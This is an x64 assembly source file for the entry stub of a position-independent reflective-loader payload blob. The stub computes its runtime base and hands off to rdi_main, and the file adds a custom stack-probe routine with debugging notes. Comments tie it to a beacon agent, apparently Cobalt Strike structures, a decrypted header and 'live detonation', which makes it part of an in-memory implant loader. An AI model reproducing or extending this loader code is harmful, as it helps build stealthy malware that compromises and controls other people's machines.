; rdi_entry.asm - stage-0 blob entry stub (x64, nasm -f win64)
;
; The whole payload blob is position independent. _rdi_entry is the blob
; entry (offset 0). It computes the runtime base of the blob with the
; classic call/pop RIP-tag trick and passes it to rdi_main (extern "C"),
; which never returns in practice (DLL_BEACON_START blocks in agent_main).
;
; Build: nasm -f win64 -o rdi_entry.o rdi_entry.asm

default rel

section .text$A
global _rdi_entry
extern rdi_main

_rdi_entry:
    push    rsi
    push    rdi
    push    rbx
    push    rbp
    push    r15
    ; 5 pushes (40 bytes) flip alignment by 8 mod 16. The original
    ; sub 0x28 flipped it again, leaving rdi_main entered at RSP == 0
    ; (mod 16) - misaligned by 8 against the x64 ABI (entry must be 8).
    ; Every call below then ran misaligned and the first movaps in a
    ; system function (the loader's SxS path) faulted. 0x30 restores the
    ; ABI: entry 8 - 40 (pushes) - 48 (sub) - 8 (call push) = 8 mod 16.
    sub     rsp, 0x30          ; shadow space + alignment
    call    _rip_tag
_rip_tag:
    pop     rbx                ; rbx = runtime base of the blob
    sub     rbx, (_rip_tag - _rdi_entry)
    mov     rcx, rbx           ; arg0 = base
    call    rdi_main
    add     rsp, 0x30
    pop     r15
    pop     rbp
    pop     rbx
    pop     rdi
    pop     rsi
    ret

; ── ___chkstk_ms ────────────────────────────────────────────────────────────
; rdi_main's frame is ~5KB (decrypted header copy + section table + the CS
; ALLOCATED_MEMORY/USER_DATA structs), so clang emits a call to the mingw
; stack-probe routine in its prologue. -nostdlib provides nothing; the DLL
; gets it from mingw's crt, the bootstrap gets it here.
; CONTRACT: RAX = frame size on entry AND STILL ON RETURN - the clang
; prologue pairs this with `sub rsp, rax`. mingw-w64's own chkstk_ms uses
; rax as the countdown and returns the remainder, which pairs with GCC's
; `sub rsp, IMM`; running that variant under clang undersized the frame by
; (size - remainder) - locals placed at rsp+0xc40 landed outside the
; frame and the first live detonation crashed at the stack base. rdx is
; the countdown scratch here (volatile, prologue-time clobber is safe);
; rax is preserved through the whole probe.
global ___chkstk_ms
___chkstk_ms:
    push    rcx
    mov     rdx, rax          ; rdx = countdown, rax = size (preserved)
    cmp     rdx, 0x1000
    lea     rcx, [rsp + 8]     ; = original RSP (ret addr slot)
    jb      .chk_end
.chk_loop:
    sub     rcx, 0x1000
    test    qword [rcx], rcx   ; touch the page - grows the stack
    sub     rdx, 0x1000
    cmp     rdx, 0x1000
    ja      .chk_loop
.chk_end:
    sub     rcx, rdx
    test    qword [rcx], rcx
    pop     rcx
    ret